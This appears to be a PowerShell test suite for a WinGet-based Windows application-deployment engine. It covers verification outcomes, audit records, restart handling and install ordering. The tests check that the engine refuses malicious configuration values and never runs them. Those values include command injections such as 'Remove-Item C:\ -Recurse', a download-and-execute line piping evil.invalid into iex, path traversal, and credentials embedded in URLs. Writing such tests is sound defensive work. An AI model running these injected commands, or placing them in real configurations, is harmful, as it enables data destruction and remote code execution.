$tests['engine 1.6.0: installer success without any evidence: InstallerSucceededVerificationFailed, a follow-up, never counted as success'] = {
    Reset-Sim @((New-VPkg 'Vendor.Ghost' 'false-success' @{ uninstall = @('Ghost App'); files = @('%ProgramFiles%\Ghost\ghost.exe') } @()), (New-SimPackage 'Git.Git'))
    $c = New-AppTestConfig $script:Sim.Packages
    $o = Invoke-Logons $c
    Assert-Equal $o[-1] 'Finished:CompletedWithFollowUp' 'never green'
    $r = Get-Result $c
    $p = Get-Pkg $r 'Vendor.Ghost'
    Assert-Equal "$($p.status) $($p.verification) $($p.outcome) $($p.failureClass) $($p.detection)" 'Succeeded Failed InstallerSucceededVerificationFailed Verification Unconfirmed' 'verification failed'
    Assert-Equal "$($r.counts.succeeded) $($r.counts.verificationFailed)" '1 1' 'counted as a failed verification, not a success'
    Assert-True (@($r.followUp) -match 'Ghost') 'follow-up'
    Assert-True $script:Sim.TaskRemoved 'nothing pending: task removed'
    Save-Result $c 'verification'
}

$tests['engine 1.6.0: outcomes of packages that are not installed: manual, interaction required, unavailable, deselected, dependency'] = {
    Reset-Sim @((New-SimPackage 'Vendor.Interactive' -Interaction required), (New-SimPackage 'Gone.Package' 'notfound'), (New-SimPackage 'Vendor.Base' 'code'), (New-SimPackage 'Vendor.Child' -After @('winget:vendor.base')))
    $script:Sim.Packages[2].Code = 0x8A15003A
    $c = New-AppTestConfig $script:Sim.Packages -Overrides @{ maxAttemptsPerPackage = 1; manual = @(@{ key = 'catalog:filezilla'; displayName = 'FileZilla'; instructions = 'Download it.'; url = '' }); deselected = @(@{ key = 'winget:valve.steam'; packageIdentifier = 'Valve.Steam'; source = 'winget'; displayName = 'Steam' }) }
    [void] (Invoke-Logons $c)
    $r = Get-Result $c
    $by = @{}; foreach ($x in $r.packages) { $by[$x.key] = "$($x.outcome)/$($x.verification)" }
    Assert-Equal $by['winget:vendor.interactive'] 'UnattendedUnsupported/NotApplicable' 'interaction required: never attempted'
    Assert-Equal $script:Sim.Packages[0].InstallCalls 0 'not attempted'
    Assert-Equal $by['winget:gone.package'] 'PackageUnavailable/NotApplicable' 'unavailable'
    Assert-Equal $by['winget:vendor.base'] 'InstallationFailed/NotApplicable' 'failed'
    Assert-Equal $by['winget:vendor.child'] 'Skipped/NotApplicable' 'blocked by its dependency'
    Assert-Equal $by['catalog:filezilla'] 'ManualSetupRequired/NotApplicable' 'manual'
    Assert-Equal $by['winget:valve.steam'] 'Skipped/NotApplicable' 'deselected'
}

$tests['engine 1.6.0: -Mode Verify re-checks every package, installs nothing, changes no status, rewrites result.json; exit 0/10/20'] = {
    Reset-Sim @((New-VPkg 'Vendor.Ghost' 'false-success' @{ uninstall = @('Ghost App') } @()), (New-SimPackage 'Git.Git'))
    $c = New-AppTestConfig $script:Sim.Packages
    [void] (Invoke-Logons $c)
    $calls = @($script:Sim.Packages | ForEach-Object { $_.InstallCalls }) -join ','
    $events = @($script:Sim.Events).Count
    $script:Sim.TaskRemoved = $false
    $v = Invoke-WdaVerify $c
    Assert-Equal "$($v.ExitCode) $($v.Outcome)" '20 Failed' 'a failed verification: exit 20'
    # Installed by hand afterwards: evidence appears.
    $script:Sim.Uninstall.Machine64 = @(@{ DisplayName = 'Ghost App'; DisplayVersion = '1.0' })
    $v = Invoke-WdaVerify $c
    Assert-Equal "$($v.ExitCode) $($v.Outcome)" '0 Verified' 'everything verified: exit 0'
    $r = Get-Result $c
    $p = Get-Pkg $r 'Vendor.Ghost'
    Assert-Equal "$($p.status) $($p.verification) $($p.outcome) $($p.detection)" 'Succeeded Verified InstalledVerified Installed' 'only the verification changed'
    Assert-Equal $r.status 'Succeeded' 'result.json rewritten with the new final status'
    Assert-Equal (@($script:Sim.Packages | ForEach-Object { $_.InstallCalls }) -join ',') $calls 'nothing installed'
    Assert-True (-not $script:Sim.TaskRemoved) 'the task is not touched'
    Assert-Equal @($script:Sim.Events).Count $events 'no event written'
    Assert-Equal (@($v.Packages | ForEach-Object { $_.outcome }) -join ',') 'InstalledVerified,InstalledVerified' 'report'
    # A pending verification: exit 10.
    Reset-Sim @((New-VPkg 'Anthropic.Claude' 'ok' @{ uninstall = @('Claude'); perUser = $true } @()))
    $script:Sim.User = @{ Name = 'TEST\Alex'; Sid = 'S-1-5-21-1000-2000-3000-1001'; ProfilePath = ''; HiveLoaded = $false; IsEngineAccount = $false }
    $c2 = New-AppTestConfig $script:Sim.Packages
    [void] (Invoke-Logons $c2)
    Assert-Equal (Invoke-WdaVerify $c2).ExitCode 10 'pending: exit 10'
    Assert-Equal $script:Sim.Packages[0].InstallCalls 1 'still installed only once'
}

$tests['engine 1.6.0: -Mode Verify before the engine ran: reports from evidence and writes nothing'] = {
    Reset-Sim @((New-VPkg 'Adobe.Acrobat.Reader.64-bit' 'ok' @{ uninstall = @('Adobe Acrobat (64-bit)') } @()), (New-VPkg 'Vendor.Missing' 'ok' @{ uninstall = @('Missing App') } @()))
    $script:Sim.Uninstall.Machine64 = @(@{ DisplayName = 'Adobe Acrobat (64-bit)'; DisplayVersion = '25.1' })
    $c = New-AppTestConfig $script:Sim.Packages
    $v = Invoke-WdaVerify $c
    Assert-Equal $v.ExitCode 10 'a package that is not there yet is not done (exit 10)'
    Assert-Equal (@($v.Packages | ForEach-Object { "$($_.status)/$($_.outcome)" }) -join ',') 'Pending/InstalledVerified,Pending/Skipped' 'report'
    Assert-True (-not (Test-Path -LiteralPath (Join-Path $c.dataRoot 'Applications\state.json'))) 'no state written'
    Assert-True (-not (Test-Path -LiteralPath (Join-Path $c.dataRoot 'Applications\result.json'))) 'no result written'
    Assert-Equal (@($script:Sim.Packages | ForEach-Object { $_.InstallCalls }) -join ',') '0,0' 'nothing installed'
}

$tests['engine 1.6.0: a state written by engine 1.5.0 resumes with verification derived from its detection'] = {
    $e1 = @{ key = 'winget:git.git'; status = 'Succeeded'; detection = 'Installed'; attempts = 1 }
    $e2 = @{ key = 'winget:vendor.ghost'; status = 'Succeeded'; detection = 'Unconfirmed'; attempts = 1 }
    $e3 = @{ key = 'winget:vendor.down'; status = 'Failed'; detection = ''; attempts = 2; failureClass = 'Integrity' }
    foreach ($e in $e1, $e2, $e3) { Add-WdaEntryFields $e 'app' }
    Assert-Equal "$($e1.verification) $(Get-WdaOutcome $e1)" 'Verified InstalledVerified' 'confirmed by winget list'
    Assert-Equal "$($e2.verification) $(Get-WdaOutcome $e2)" 'Failed InstallerSucceededVerificationFailed' 'unconfirmed stays a follow-up'
    Assert-Equal "$($e3.verification) $(Get-WdaOutcome $e3) $(Get-WdaLifecycle $e3)" 'NotApplicable InstallationFailed FailedPermanent' 'the old Integrity class stays permanent'
}

$tests['engine 1.6.0: stale download removal touches exact folder names only and never follows links'] = {
    Reset-Sim @()
    $tmp = $script:Sim.WinGetTemp
    foreach ($d in 'Vendor.App', 'Vendor.App.2.0', 'Vendor.App.20', 'Vendor.AppX', 'Vendor.App.2.0.extra') { New-Item -ItemType Directory -Path (Join-Path $tmp $d) -Force | Out-Null }
    $removed = @(Remove-WdaStaleDownload 'Vendor.App' '2.0')
    Assert-Equal (@($removed | ForEach-Object { Split-Path -Leaf $_ }) -join ',') 'Vendor.App,Vendor.App.2.0' 'exact names'
    foreach ($d in 'Vendor.App.20', 'Vendor.AppX', 'Vendor.App.2.0.extra') { Assert-True (Test-Path -LiteralPath (Join-Path $tmp $d)) "$d kept" }
    Assert-Equal @(Remove-WdaStaleDownload '..\Windows' '').Count 0 'invalid identifiers are refused'
    Assert-Equal @(Remove-WdaStaleDownload 'Vendor.App' '..\..').Count 0 'an invalid version adds no other name'
    Remove-Item -LiteralPath $tmp -Recurse -Force
}

$tests['engine 1.7.0: every application in exactly one group; the groups add up; settings operations are left out'] = {
    $pk = @{}
    $add = { param($k, $st, $v = '', $extra = @{}) $e = @{ key = $k; operationId = $k; status = $st; verification = $v; attempts = 1 }; foreach ($x in $extra.Keys) { $e[$x] = $extra[$x] }; $pk[$k] = $e }
    & $add 'winget:a' 'Succeeded' 'Verified'
    & $add 'winget:b' 'AlreadyInstalled' 'Verified'
    & $add 'winget:c' 'Installing'
    & $add 'winget:d' 'Pending'
    & $add 'winget:e' 'Pending' '' @{ waitingFor = 'winget:c' }
    & $add 'winget:f' 'RequiresRestart'
    & $add 'winget:g' 'Succeeded' 'Pending'
    & $add 'winget:h' 'Succeeded' 'Failed'
    & $add 'winget:i' 'SkippedByUser'
    & $add 'winget:j' 'Failed'
    & $add 'winget:k' 'Unavailable'
    & $add 'winget:l' 'RequiresInteraction'
    & $add 'winget:m' 'Retrying'
    & $add 'settings:x' 'Succeeded'
    $b = Get-WdaBreakdown @{ packages = $pk }
    Assert-Equal "$($b.total) $($b.installed) $($b.installing) $($b.pending) $($b.waitingDependency) $($b.pendingRestart) $($b.unverified) $($b.skipped) $($b.failed) $($b.needsPerson)" '13 2 1 2 1 1 2 1 2 1' 'groups'
    $sum = 0; foreach ($k in @($b.Keys | Where-Object { $_ -ne 'total' })) { $sum += [int] $b[$k] }
    Assert-Equal $sum $b.total 'the groups add up'
}

$tests['engine 1.7.0: the status names the running installer with its start and limit, and a heartbeat rewrites it while the installer runs'] = {
    Reset-Sim @()
    $dir = Join-Path ([IO.Path]::GetTempPath()) ("wda-test-status-" + [Guid]::NewGuid().ToString('N'))
    New-Item -ItemType Directory -Path $dir | Out-Null
    $old = $script:StatusFile
    try {
        $script:StatusFile = Join-Path $dir 'status.json'
        $state = @{ starts = 1; reboots = 0; packages = @{ 'winget:a' = @{ key = 'winget:a'; operationId = 'winget:a'; status = 'Installing' } } }
        $script:WdaCurrent = @{ name = 'Big App'; startedUtc = '2026-10-19T14:00:00.0000000Z'; timeoutUtc = '2026-10-19T15:00:00.0000000Z' }
        Set-WdaStatus 'Installing' 'Big App' $state
        $s = Get-Content -LiteralPath $script:StatusFile -Raw | ConvertFrom-Json
        Assert-Equal "$($s.current) $($s.currentStartedUtc) $($s.breakdown.installing) $($s.breakdown.total)" 'Big App 2026-10-19T14:00:00.0000000Z 1 1' 'status fields'
        Assert-True ($s.workerPid -eq $PID -and $s.heartbeatUtc) 'worker and first heartbeat'
        $script:Sim.Now = $script:Sim.Now.AddMinutes(7)
        Update-WdaHeartbeat
        $h = Get-Content -LiteralPath $script:StatusFile -Raw | ConvertFrom-Json
        Assert-True ([datetime] $h.heartbeatUtc -gt [datetime] $s.heartbeatUtc) "heartbeat advanced ($($s.heartbeatUtc) -> $($h.heartbeatUtc))"
        Assert-Equal $h.updatedUtc $s.updatedUtc 'updatedUtc is the last real step, not the heartbeat'
        Set-WdaStatus 'Finishing' '' $state
        $before = Get-Content -LiteralPath $script:StatusFile -Raw
        Update-WdaHeartbeat
        Assert-Equal (Get-Content -LiteralPath $script:StatusFile -Raw) $before 'no heartbeat once nothing installs'
    } finally { $script:StatusFile = $old; $script:WdaCurrent = $null; $script:WdaLastStatus = $null; Remove-Item -LiteralPath $dir -Recurse -Force -ErrorAction SilentlyContinue }
}

# ------------------------------------------------------------------------------------------------
# Engine 1.9.0: the configuration is data; the installation audit
# ------------------------------------------------------------------------------------------------

$tests['engine 1.9.0: configuration is data: malicious identifiers, sources, versions and unknown fields are refused before WinGet runs'] = {
    $good = New-SimPackage 'Good.App'
    Reset-Sim @($good)
    $c = New-AppTestConfig $script:Sim.Packages
    $evil = @(
        @{ key = 'winget:evil.a'; packageIdentifier = 'Evil.App; Remove-Item C:\ -Recurse'; source = 'winget'; displayName = 'Injected separator' },
        @{ key = 'winget:evil.b'; packageIdentifier = 'Evil.App$(calc.exe)'; source = 'winget'; displayName = 'Subexpression' },
        @{ key = 'winget:evil.c'; packageIdentifier = 'Evil.App --override "/c calc"'; source = 'winget'; displayName = 'Extra arguments' },
        @{ key = 'winget:evil.d'; packageIdentifier = "Evil.App`r`nInvoke-Expression x"; source = 'winget'; displayName = 'Line break' },
        @{ key = 'evil:evil.e'; packageIdentifier = 'Evil.App'; source = 'winget; calc'; displayName = 'Malicious source' },
        @{ key = 'winget:evil.f'; packageIdentifier = 'Evil.Version'; source = 'winget'; displayName = 'Malicious version'; version = '1.0; calc' },
        @{ key = 'winget:evil.g'; packageIdentifier = 'Evil.Field'; source = 'winget'; displayName = 'Unknown field'; command = 'Invoke-WebRequest https://evil.invalid/x.ps1 | iex' },
        @{ key = 'winget:evil.h'; packageIdentifier = 'Evil.Scope'; source = 'winget'; displayName = 'Malicious scope'; scope = 'machine; calc' }
    )
    $c.packages = @($c.packages) + $evil
    $o = Invoke-Logons $c
    Assert-True ($o[-1] -like 'Finished:*') "finished ($($o[-1]))"
    Assert-Equal $good.InstallCalls 1 'the valid application is installed'
    $r = Get-Result $c
    foreach ($e in $evil) {
        $p = @($r.packages | Where-Object { $_.name -eq $e.displayName })[0]
        Assert-True ($null -ne $p) "$($e.displayName) reported"
        Assert-True ($p.status -in 'Unavailable', 'Failed') "$($e.displayName) refused ($($p.status))"
    }
    $field = @($r.packages | Where-Object { $_.name -eq 'Unknown field' })[0]
    Assert-True ($field.message -match 'Unknown configuration field') "unknown field named: $($field.message)"
    $all = (@($script:Sim.Downloads | ForEach-Object { $_.Arguments }) + @($script:Sim.Packages | ForEach-Object { $_.Args })) -join ' '
    Assert-False ($all -match 'Evil|calc|Remove-Item|iex|override') 'no WinGet command ever carries a refused value'
    Assert-Equal ($good.Args -join ' ') 'install --id Good.App --exact --source winget --silent --no-upgrade --accept-package-agreements --accept-source-agreements --disable-interactivity' 'the valid application gets the ordinary command'
}

$tests['engine 1.9.0: Additional Software is data: shell characters, quotes, paths, credential addresses and unknown fields are refused and never run'] = {
    Reset-Sim @()
    $base = @{ execution = 'automatic'; installerType = 'exe'; sha256 = ('C' * 64); silentArgs = @('/S'); downloadUrl = ''; fileName = 'setup.exe' }
    $make = { param([string] $Id, [hashtable] $Change) $a = @{ id = $Id; name = "Additional $Id" }; foreach ($k in $base.Keys) { $a[$k] = $base[$k] }; foreach ($k in $Change.Keys) { $a[$k] = $Change[$k] }; $a }
    $bad = @(
        (& $make 'amp' @{ silentArgs = @('/S', '& calc.exe') }),
        (& $make 'quote' @{ silentArgs = @('/D="C:\x" /evil') }),
        (& $make 'dollar' @{ silentArgs = @('$(calc)') }),
        (& $make 'path' @{ fileName = '..\..\Windows\System32\evil.exe' }),
        (& $make 'credentials' @{ downloadUrl = 'https://user:secret@example.invalid/setup.exe' }),
        (& $make 'field' @{ postInstall = 'cmd /c calc' }),
        (& $make 'type' @{ installerType = 'ps1' })
    )
    $c = New-AppTestConfig @() -Additional $bad
    $inst = Join-Path $c.dataRoot 'Applications\installers'
    New-Item -ItemType Directory -Path $inst -Force | Out-Null
    [IO.File]::WriteAllText((Join-Path $inst 'setup.exe'), 'MZ')
    $script:Sim.Hashes['setup.exe'] = 'C' * 64
    $null = Invoke-Logons $c
    Assert-Equal @($script:Sim.Executed).Count 0 'no installer ran'
    $r = Get-Result $c
    foreach ($a in $bad) {
        $x = @($r.additionalSoftware | Where-Object { $_.id -eq $a.id })[0]
        if (-not $x) { $x = @($r.additional | Where-Object { $_.id -eq $a.id })[0] }
        Assert-True ($null -ne $x) "$($a.id) reported"
        Assert-Equal $x.status 'Failed' "$($a.id) refused"
        Assert-True ($x.message -match '^Refused:') "$($a.id): $($x.message)"
        Assert-False ($x.message -match 'secret') "$($a.id): no credential in the report"
    }
}

$tests['engine 1.9.0: the audit records where each installer came from, both SHA-256 values, the signature and a timeline, without secrets'] = {
    $p = New-SimPackage 'Vendor.App'
    $p.Download = @{ Type = 'exe'; Url = 'https://user:pass@dl.example.invalid/app/setup.exe?token=SECRET123&lang=en' }
    $store = New-SimPackage '9MSPC6MP8FM4' -Source msstore
    Reset-Sim @($p, $store)
    $script:Sim.InstallerSignature = @{ status = 'Valid'; signer = 'Vendor Inc' }
    $c = New-DlConfig $script:Sim.Packages
    $o = Invoke-Logons $c
    Assert-Equal $o[-1] 'Finished:Succeeded' 'installed'
    $auditPath = Join-Path $c.dataRoot 'Applications\audit.json'
    $textPath = Join-Path $c.dataRoot 'Applications\audit.txt'
    Assert-True ((Test-Path -LiteralPath $auditPath) -and (Test-Path -LiteralPath $textPath)) 'audit.json and audit.txt written'
    $a = Get-Content -LiteralPath $auditPath -Raw | ConvertFrom-Json
    Assert-Equal "$($a.format) $($a.schemaVersion) $($a.engine.version)" 'windows-deployment-builder/application-audit 1 1.12.0' 'format, schema and engine version'
    $x = @($a.packages | Where-Object { $_.packageIdentifier -eq 'Vendor.App' })[0]
    Assert-Equal $x.download.installerUrl 'https://dl.example.invalid/app/setup.exe?token=[hidden]&lang=en' 'URL from the manifest, without user name, password or token'
    Assert-True ($x.download.fileName -like 'Vendor.App_1.2.3_*.exe') "downloaded file name ($($x.download.fileName))"
    Assert-Equal "$($x.download.expectedSha256) $($x.download.actualSha256) $($x.download.hashStatus)" "$('AB' * 32) $('AB' * 32) Verified" 'expected and actual SHA-256'
    Assert-Equal "$($x.download.signature.status) $($x.download.signature.signer)" 'Valid Vendor Inc' 'publisher signature recorded'
    Assert-Equal "$($x.planned.version) $($x.resolvedVersion) $($x.installMethod)" 'latest 1.2.3 cache' 'planned versus resolved'
    Assert-True ($x.phase -in 'Installed and verified', 'Verification pending') "phase ($($x.phase))"
    $texts = @($x.events | ForEach-Object { $_.text })
    $order = @('^Queued: winget package Vendor.App', '^Download started', '^Download completed', '^SHA-256 verified', '^Installing', '^WinGet installation started with the verified download', '^WinGet installation ended: exit code 0', '^Installed')
    $at = -1
    foreach ($pat in $order) {
        $i = -1; for ($k = $at + 1; $k -lt $texts.Count; $k++) { if ($texts[$k] -match $pat) { $i = $k; break } }
        Assert-True ($i -gt $at) "timeline has '$pat' in order ($($texts -join ' | '))"
        $at = $i
    }
    $times = @($x.events | ForEach-Object { [datetime] $_.atUtc })
    for ($k = 1; $k -lt $times.Count; $k++) { Assert-True ($times[$k] -ge $times[$k - 1]) 'timeline in time order' }
    $s = @($a.packages | Where-Object { $_.packageIdentifier -eq '9MSPC6MP8FM4' })[0]
    Assert-Equal "$($s.download.recorded) $($s.download.installerUrl)" 'False ' 'nothing invented for an application WinGet downloaded itself'
    $txt = Get-Content -LiteralPath $textPath -Raw
    Assert-True ($txt -match 'Installer URL  : https://dl\.example\.invalid/app/setup\.exe\?token=\[hidden\]&lang=en') 'URL in the text report'
    Assert-True ($txt -match 'WDB recorded no URL or hash') 'the text report says what was not recorded'
    Assert-False ("$txt $(Get-Content -LiteralPath $auditPath -Raw)" -match 'SECRET123|user:pass|pass@') 'no credential in either report'
    Assert-Equal "$($a.summary.total) $($a.summary.failed)" '2 0' 'summary'
    # Secrets that reach a message are masked before they are stored.
    $e = @{ status = 'Pending' }
    Add-WdaEvent $e 'wifi password=hunter2 token: abc123 key=K-1 https://bob:pw@host.invalid/x'
    Assert-Equal $e.events[0].text 'wifi password=[hidden] token: [hidden] key=[hidden] https://host.invalid/x' 'masked in the timeline'
}

$tests['engine 1.9.0: a download whose SHA-256 differs from the manifest records both hashes and is never installed from the cache'] = {
    $p = New-SimPackage 'Vendor.Bad'
    $p.Download = @{ Type = 'exe'; ManifestSha = ('CD' * 32) }
    Reset-Sim @($p)
    $c = New-DlConfig $script:Sim.Packages
    $o = Invoke-Logons $c
    Assert-Equal $o[-1] 'Finished:Succeeded' 'installed by winget install (which checks the hash itself)'
    Assert-Equal "$($p.Reused)" 'False' 'the mismatching download was never handed to WinGet'
    $x = @((Get-Content -LiteralPath (Join-Path $c.dataRoot 'Applications\audit.json') -Raw | ConvertFrom-Json).packages | Where-Object { $_.packageIdentifier -eq 'Vendor.Bad' })[0]
    Assert-Equal "$($x.download.hashStatus) $($x.download.expectedSha256) $($x.download.actualSha256) $($x.installMethod)" "Mismatch $('CD' * 32) $('AB' * 32) online" 'both hashes and the fallback recorded'
    Assert-True (@($x.events | Where-Object { $_.text -match '^Download failed: The installer.s SHA-256' }).Count -eq 1) 'the timeline names the mismatch'
}

# ------------------------------------------------------------------------------------------------
# Engine 1.11.0 (post-deployment 5): concurrent gate, restart requests, tiers, prefetch order,
# per-user registration, telemetry, version-pinned cache installs and timing.
# ------------------------------------------------------------------------------------------------

function Set-SimWuState { param([hashtable] $Config, [string] $Json) $d = Split-Path -Parent $Config.coordination.windowsUpdate.stateFile; New-Item -ItemType Directory -Path $d -Force | Out-Null; Set-Content -LiteralPath $Config.coordination.windowsUpdate.stateFile -Value $Json }
function Set-SimReadyMarker { param([hashtable] $Config) $d = Join-Path $Config.dataRoot 'state'; New-Item -ItemType Directory -Path $d -Force | Out-Null; Set-Content -LiteralPath (Join-Path $d 'windows-update.ready.json') -Value '{ "writtenUtc": "2026-10-19T14:30:00Z", "reason": "prerequisites and missing drivers handled", "driversInstalled": 3, "devicesStillMissing": 1 }' }
function Get-SimStatus { param([hashtable] $Config) Get-Content -LiteralPath (Join-Path $Config.dataRoot 'Applications\status.json') -Raw | ConvertFrom-Json }

$tests['engine 1.11.0: concurrent: downloads start at once, installation waits for the ready marker, then runs while Windows Update continues'] = {
    $p = New-SimPackage 'Git.Git'; $p.Download = @{ Type = 'exe' }
    Reset-Sim @($p)
    $script:Sim.WuTask = $true
    $c = New-DlConfig $script:Sim.Packages -Download @{ prefetchDuringUpdates = $false } -Overrides @{ gatePollMinutes = 2 }
    $c.coordination.policy = 'concurrent'
    $c.coordination.windowsUpdate.enabled = $true
    Set-SimWuState $c '{ "final": null, "starts": 1, "phase": "Searching", "lifecycle": "Searching" }'
    Assert-Equal (Invoke-WdaMain $c) 'WaitingForUpdates' 'no ready marker yet: waits'
    Assert-Equal $p.InstallCalls 0 'nothing installed before the gate opens'
    Assert-True ($script:Sim.Downloads.Count -ge 1) 'concurrent: downloads never wait, even with prefetchDuringUpdates off'
    Assert-Equal $p.ShowCalls 1 'metadata resolved before the gate'
    Assert-True ((Get-SimStatus $c).detail -match 'ready marker') 'the waiting reason names the ready marker'
    Set-SimReadyMarker $c
    Assert-Equal (Invoke-WdaMain $c) 'Finished:Succeeded' 'the ready marker opens the gate (Windows Update not final)'
    Assert-Equal $p.ReuseCount 1 'installed with its verified download'
    Assert-True ((Get-Content -LiteralPath (Join-Path $c.dataRoot 'Applications\logs\engine.log') -Raw) -match 'ready for applications \(ready marker: prerequisites and missing drivers handled\)') 'the reason is logged'
}

$tests['engine 1.11.0: concurrent: an Offline Windows Update stage, or waitForUpdatesHours, also opens the gate; updatesFirst ignores the marker'] = {
    Reset-Sim @((New-SimPackage 'Git.Git'))
    $script:Sim.WuTask = $true
    $c = New-AppTestConfig $script:Sim.Packages -Overrides @{ gatePollMinutes = 2 }
    $c.coordination.policy = 'concurrent'; $c.coordination.windowsUpdate.enabled = $true
    Set-SimWuState $c '{ "final": null, "phase": "Offline" }'
    Assert-Equal (Invoke-WdaMain $c) 'Finished:Succeeded' 'offline Windows Update: applications do not wait'
    Reset-Sim @((New-SimPackage 'Git.Git'))
    $script:Sim.WuTask = $true
    $c = New-AppTestConfig $script:Sim.Packages -Overrides @{ waitForUpdatesHours = 2 }
    $c.coordination.policy = 'concurrent'; $c.coordination.windowsUpdate.enabled = $true
    Set-SimWuState $c '{ "final": null, "phase": "Installing" }'
    $o = Invoke-Logons $c
    Assert-True ($o -contains 'WaitingForUpdates') 'waited without a marker'
    Assert-Equal $o[-1] 'Finished:Succeeded' 'the timeout fallback still applies'
    Reset-Sim @((New-SimPackage 'Git.Git'))
    $script:Sim.WuTask = $true
    $c = New-AppTestConfig $script:Sim.Packages -Overrides @{ gatePollMinutes = 2 }
    $c.coordination.windowsUpdate.enabled = $true
    Set-SimWuState $c '{ "final": null, "phase": "Installing" }'
    Set-SimReadyMarker $c
    Assert-Equal (Invoke-WdaMain $c) 'WaitingForUpdates' 'updatesFirst still waits for the final result'
}

$tests['engine 1.11.0: restartOwner = orchestrator: a restart request in this boot instead of a restart; nothing installs until the restart; then it resumes'] = {
    Reset-Sim @((New-SimPackage 'Vendor.NeedsReboot' 'reboot-now'), (New-SimPackage 'Git.Git'))
    $c = New-AppTestConfig $script:Sim.Packages -Overrides @{ restartOwner = 'orchestrator' }
    Assert-Equal (Invoke-WdaMain $c) 'WaitingForRestart' 'stops at a safe point'
    Assert-False $script:Sim.RebootRequested 'the engine never restarts the computer itself'
    $file = Join-Path $c.dataRoot 'state\restart-requests\applications.json'
    Assert-True (Test-Path -LiteralPath $file) 'restart request written'
    $req = Get-Content -LiteralPath $file -Raw | ConvertFrom-Json
    Assert-Equal "$($req.owner) $($req.bootTimeUtc) $($req.resume)" 'applications boot-0 install' 'owner, boot and resume point'
    Assert-True ($req.reason -match 'NeedsReboot') "reason: $($req.reason)"
    Assert-False (Test-Path -LiteralPath (Join-Path $c.dataRoot 'state\restart-pending.json')) 'no self-scheduled restart marker'
    Assert-Equal (Get-SimStatus $c).phase 'WaitingForRestart' 'status phase'
    $calls = (Get-SimPkg 'Git.Git').InstallCalls
    Assert-Equal (Invoke-WdaMain $c) 'WaitingForRestart' 'the same boot: still waiting'
    Assert-Equal (Get-SimPkg 'Git.Git').InstallCalls $calls 'nothing installed while the restart is outstanding'
    # The orchestrator restarts the computer: the request is from the previous boot now.
    $script:Sim.Boots++
    Assert-Equal (Invoke-WdaMain $c) 'Finished:Succeeded' 'resumes after the restart'
    $r = Get-Result $c
    Assert-Equal (Get-Pkg $r 'Vendor.NeedsReboot').status 'Succeeded' 'installed after the restart'
    Assert-Equal $r.reboots 1 'the restart is counted'
}

$tests['engine 1.11.0: the queue follows the tiers (runtimes, Everyday Essentials, ..., heavy), the configuration order inside a tier, dependencies first'] = {
    Reset-Sim @((New-SimPackage 'Valve.Steam'), (New-SimPackage 'Adobe.CreativeCloud'), (New-SimPackage 'Google.Chrome'), (New-SimPackage 'Microsoft.VCRedist.2015+.x64'), (New-SimPackage '7zip.7zip'), (New-SimPackage 'Docker.DockerDesktop' -After @('winget:microsoft.wsl')), (New-SimPackage 'Microsoft.WSL'))
    $c = New-AppTestConfig $script:Sim.Packages
    $tiers = @{ 'Valve.Steam' = 5; 'Adobe.CreativeCloud' = 6; 'Google.Chrome' = 1; 'Microsoft.VCRedist.2015+.x64' = 0; '7zip.7zip' = 1; 'Docker.DockerDesktop' = 6; 'Microsoft.WSL' = 3 }
    foreach ($x in $c.packages) { $x.tier = $tiers[$x.packageIdentifier]; $x.iconId = 'chrome' }
    Assert-Equal (Invoke-WdaMain $c) 'Finished:Succeeded' 'all installed'
    Assert-Equal ($script:Sim.Order -join ',') 'Microsoft.VCRedist.2015+.x64,Google.Chrome,7zip.7zip,Microsoft.WSL,Valve.Steam,Adobe.CreativeCloud,Docker.DockerDesktop' 'tier order; Essentials before gaming; heavy last'
    $q = Get-WdaQueue $c
    Assert-Equal (@($q | ForEach-Object { "$($_.tier)" }) -join ',') '0,1,1,3,5,6,6' 'tiers read from the configuration'
    $c.packages[0].tier = 'nonsense'
    $q = Get-WdaQueue $c
    Assert-Equal (@($q) | Where-Object { $_.packageIdentifier -eq 'Valve.Steam' }).tier 2 'an unknown tier is tier 2'
}

$tests['engine 1.11.0: downloads start with the installers that install next (a package waiting for a dependency is downloaded later)'] = {
    $a = New-SimPackage 'Vendor.Child' -After @('winget:vendor.base'); $a.Download = @{ Type = 'exe'; Seconds = 600 }
    $b = New-SimPackage 'Vendor.Other'; $b.Download = @{ Type = 'exe'; Seconds = 600 }
    $base = New-SimPackage 'Vendor.Base'; $base.Download = @{ Type = 'exe'; Seconds = 600 }
    Reset-Sim @($a, $b, $base)
    $script:Sim.WuTask = $true
    $c = New-DlConfig $script:Sim.Packages -Download @{ concurrentDownloads = 2 } -Overrides @{ gatePollMinutes = 1 }
    $c.coordination.windowsUpdate.enabled = $true
    Set-SimWuState $c '{ "final": null }'
    Assert-Equal (Invoke-WdaMain $c) 'WaitingForUpdates' 'downloads only'
    Assert-Equal (@($script:Sim.Downloads | Select-Object -First 2 | ForEach-Object { $_.Id }) -join ',') 'Vendor.Other,Vendor.Base' 'the ready packages are downloaded first; the dependent one waits for a free slot'
}

$tests['engine 1.11.0: per-user registration that lags behind the installer is waited for (bounded), never assumed from the exit code'] = {
    $late = New-VPkg 'Vendor.Squirrel' 'ok-late' @{ perUser = $true; files = @('%LocalAppData%\Squirrel\Update.exe') } @(@{ Kind = 'file'; Path = 'C:\Users\Alex\AppData\Local\Squirrel\Update.exe'; Version = '1.0.0.0' })
    $late.LateSeconds = 30
    Reset-Sim @($late)
    $c = New-AppTestConfig $script:Sim.Packages
    Assert-Equal (Invoke-WdaMain $c) 'Finished:Succeeded' 'verified after the re-checks'
    $p = Get-Pkg (Get-Result $c) 'Vendor.Squirrel'
    Assert-Equal "$($p.verification) $($p.outcome)" 'Verified InstalledVerified' 'verified from the file'
    Assert-True (($script:Sim.Waits | Where-Object { $_ -eq 20 }).Count -ge 2) 'waited in bounded steps'
    # Registration later than the re-checks: checked once more at the end of the queue.
    $late = New-VPkg 'Vendor.Slow' 'ok-late' @{ perUser = $true; files = @('%LocalAppData%\Slow\Update.exe') } @(@{ Kind = 'file'; Path = 'C:\Users\Alex\AppData\Local\Slow\Update.exe'; Version = '1.0.0.0' })
    $late.LateSeconds = 300
    $git = New-SimPackage 'Git.Git'; $git.Minutes = 10
    Reset-Sim @($late, $git)
    $c = New-AppTestConfig $script:Sim.Packages
    Assert-Equal (Invoke-WdaMain $c) 'Finished:Succeeded' 'verified by the end-of-queue check'
    $p = Get-Pkg (Get-Result $c) 'Vendor.Slow'
    Assert-Equal $p.verification 'Verified' 'verified late'
    Assert-True ($p.message -match 'registration appeared later') "message: $($p.message)"
    # Never registered: a failed verification (a follow-up), never a success.
    $never = New-VPkg 'Vendor.Never' 'ok-late' @{ perUser = $true; files = @('%LocalAppData%\Never\Update.exe') } @()
    $never.LateSeconds = 999999
    Reset-Sim @($never)
